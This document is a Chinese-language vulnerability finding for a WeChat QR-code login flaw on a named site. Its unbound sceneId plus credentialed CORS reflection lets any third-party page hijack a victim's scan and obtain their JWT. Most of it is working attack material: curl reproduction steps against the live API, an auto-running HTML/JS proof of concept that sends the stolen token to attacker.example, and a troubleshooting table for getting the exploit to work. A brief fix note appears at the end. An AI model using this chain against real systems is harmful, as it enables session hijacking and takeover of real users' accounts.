# 微信扫码登录 sceneId 未绑定 + CORS 反射 → 任意页面劫持扫码流程换取受害者 JWT

## 0. 适用面（换目标怎么认）
- 登录页走微信扫码，接口形态高度一致：
  - `GET /api/v1/user/wxCode` → 返回 `{url, ticket, sceneId, expireSeconds}`
  - `GET /api/v1/user/checkQrLogin?sceneId=<SID>` → `{ret:"0"|"1", unionid, openid}`
  - `POST /api/v1/user/login` body `{"sceneId":"<SID>"}` → 确认后返回 `LoginSingDto`（含 token）
- 统一响应风格 `{"code":..,"msg":..,"data":..}`（Spring Boot + 全局 Result）。
- 三个接口都不需要 Token/Cookie。
- 同一 API 的 CORS 反射任意 Origin + `Access-Control-Allow-Credentials: true`（`vary: Origin` 是线索）。
- 前端 bundle 里 grep `sceneId|checkQrLogin|wxCode` 即可定位。

## 1. 漏洞原理（为什么成立）
1. `wxCode` 把 `sceneId` 直接返回给**调用方**，服务端不把它与“发起扫码的浏览器会话/IP/一次性 state”绑定。
2. `checkQrLogin` 只按 `sceneId` 查扫码状态，不校验调用方身份。
3. `login` 只按 `sceneId` 换 token，同样不校验调用方。
4. API 的 CORS 反射任意 `Origin`（含 `null`）且允许凭据 → 攻击者页面不仅能发这些请求，还能**跨域读取响应**，包括最终含 token 的 JSON。
=> 攻击者在自己的页面生成二维码 → 诱导受害者用微信扫码确认 → 立即用同一 `sceneId` 换到受害者 JWT。

## 2. 前置条件
- 目标 443 可达，无需任何凭据。
- 受害者持有目标站点的微信账号，并扫描攻击者页面展示的二维码、在微信里点确认（唯一的人类动作）。
- 攻击者页面托管在任意第三方域（或 `data:`/sandbox `null` 源）。
- 执行机若配置了 HTTP 代理，curl 一律加 `--noproxy '*'`，否则回显不是目标的。

## 3. 命令行完整复现

```bash
T=https://api.jiaotuai.cn
EVIL='https://evil.example'

# 3.1 跨域生成二维码，读 sceneId / ticket
curl -sk --noproxy '*' -D /tmp/h1.txt -o /tmp/wxcode.json \
  "$T/api/v1/user/wxCode" -H "Origin: $EVIL"
grep -iE 'HTTP/|access-control|vary' /tmp/h1.txt; cat /tmp/wxcode.json
# 期望：200 + access-control-allow-origin: https://evil.example + access-control-allow-credentials: true
#       {"code":200,...,"data":{"url":"http://weixin.qq.com/q/...","ticket":"gQ...","sceneId":"<SID>"}}

SID=$(python3 -c "import json;print(json.load(open('/tmp/wxcode.json'))['data']['sceneId'])")
TICKET=$(python3 -c "import json;print(json.load(open('/tmp/wxcode.json'))['data']['ticket'])")

# 3.2 证明 ticket 是真实可扫的二维码（不是假数据）
curl -sk --noproxy '*' -o /tmp/qr.jpg -w 'http=%{http_code} type=%{content_type} size=%{size_download}\n' \
  -G 'https://mp.weixin.qq.com/cgi-bin/showqrcode' --data-urlencode "ticket=$TICKET"
file /tmp/qr.jpg     # JPEG image data, 430x430

# 3.3 跨域轮询扫码状态
curl -sk --noproxy '*' -D - "$T/api/v1/user/checkQrLogin?sceneId=$SID" -H "Origin: $EVIL"
# 未扫码：{"code":200,"data":{"ret":"0","unionid":null,"openid":null}}
# 受害者确认后：ret 变 "1"

# 3.4 用同一 sceneId 换 token（受害者确认后再执行）
curl -sk --noproxy '*' -D - -X POST "$T/api/v1/user/login" \
  -H 'Content-Type: application/json' -H "Origin: $EVIL" \
  --data "{\"sceneId\":\"$SID\"}"
# 未扫码：{"code":500,"msg":"请去扫码","data":null}
# 已确认：{"code":200,...,"data":{"token":"<受害者JWT>", ...}}
```

## 4. 浏览器侧 PoC（关键：证明跨域可读，而不是只能发请求）
托管到任意域名（或本地 `python3 -m http.server 8000`），受害者打开即自动跑：

```html
<!doctype html><meta charset="utf-8">
<pre id="out"></pre><img id="qr" width="220">
<script>
const API = 'https://api.jiaotuai.cn';
const log = (...a) => out.textContent += a.join(' ') + '\n';
(async () => {
  try {
    const j = await (await fetch(API + '/api/v1/user/wxCode', {credentials:'include'})).json();
    const sid = j.data.sceneId;
    log('sceneId=', sid);
    qr.src = 'https://mp.weixin.qq.com/cgi-bin/showqrcode?ticket=' + encodeURIComponent(j.data.ticket);
    for (;;) {
      const s = await (await fetch(API + '/api/v1/user/checkQrLogin?sceneId=' + encodeURIComponent(sid),
                                   {credentials:'include'})).json();
      log('ret=', s.data.ret);
      if (s.data.ret === '1') {
        const t = await (await fetch(API + '/api/v1/user/login', {
          method: 'POST', credentials: 'include',
          headers: {'Content-Type':'application/json'},
          body: JSON.stringify({sceneId: sid})
        })).json();
        log('LOGIN=', JSON.stringify(t));
        // 外带 token
        new Image().src = 'https://attacker.example/collect?t=' + encodeURIComponent(JSON.stringify(t));
        break;
      }
      await new Promise(r => setTimeout(r, 2000));
    }
  } catch (e) { log('ERR', e.message); }
})();
</script>
```

判定“真能跨域读”的硬标准：
- DevTools Network 里 `wxCode` / `checkQrLogin` / `login` 三个跨域请求均为 200，且 Console 能打印业务 JSON；
- 若 `fetch` 抛 `CORS policy` 或 `r.text()` 读不到 → ACAO/ACAC 组合不成立，回看响应头；
- `Origin: null`（sandbox iframe / data: URL）同样能读，说明任意无源上下文也可利用。

## 5. 阴性对照（区分“CORS 是 api 自己的配置”）
同一攻击页 `fetch('https://www.jiaotuai.cn/...')` 会报：
`Access to fetch ... blocked by CORS policy: No 'Access-Control-Allow-Origin' header`。
而 api.jiaotuai.cn 能读 → 可读性来自 api 自身 CORS 配置，不是浏览器不执行同源策略。

## 6. 判定成立的四条（全中才落 finding）
1. `wxCode` 在第三方 Origin 下返回 200 且带 `sceneId`；
2. 该 `ticket` 能换出真实 430x430 微信二维码；
3. `checkQrLogin` 对任意调用方按 `sceneId` 返回状态（无会话绑定、无一次性 state）；
4. `login` 在 `ret=1` 后仅凭 `sceneId` 返回含 token 的响应，且响应被 ACAO 反射 + ACAC true 允许跨域读取。

## 7. 失败时的常见原因
| 现象 | 原因 | 处置 |
|---|---|---|
| 响应头无 ACAO | 漏发 `Origin`（该 API 只在有 Origin 时返回 CORS 头） | 显式 `-H 'Origin: https://evil.example'` |
| 回显像别的站/被改写 | 本机 HTTP 代理 | `curl --noproxy '*'` 或直接设 `no_proxy` |
| `wxCode` 404/405 | 接口前缀不同 | 从前端 bundle grep `/api/v1/user/(wxCode|checkQrLogin|login)`，或换 bate/staging 域名 |
| `checkQrLogin` 一直 `ret=0` | 受害者没扫/没确认；二维码过期（`expireSeconds`，本例 86400s） | 重新生成二维码并尽快扫 |
| `login` 一直 `"请去扫码"` | 未确认就调用；`sceneId` 已消费/过期 | 等 `ret=1` 再调；一次扫码对应一个新 sceneId |
| 浏览器报 CORS | ACAO 是固定白名单或 ACAC 缺失 | 换两个不同 Origin 对比；若两次都回同一站内域名则不可利用 |
| `login` 返回 200 但无 token 字段 | 版本字段名不同 | 直接打印完整 JSON 找 token/accessToken/authorization 字段 |

## 8. 与同类条目的边界
- 同目标的 CORS 配置缺陷条目（`cors-any-origin-reflect-allow-credentials-null-preflight`）只证明“任意源可跨域读公开业务数据”，定级 medium，且当时缺一个自动携带凭据的环节。
- 本条是完整会话劫持链：把 CORS 从“读公开数据”升级为“读/receive 受害者 JWT”，定级 high。两条应同时存在：CORS 是底座，本条是实际利用路径。

## 9. 影响
- 任意第三方页面（含 `null` 源）可静默完成登录态劫持：受害者只做“扫码确认”这一正常动作，JWT 即落到攻击者手里。
- 拿到 JWT 后可直接调用所有登录态业务接口（读/写受害者账号数据）。
- 修复要点（供对照）：`sceneId` 绑定发起方会话/浏览器指纹 + 一次性 `state`；`login` 要求同源同会话；CORS 改白名单且不开 `credentials`。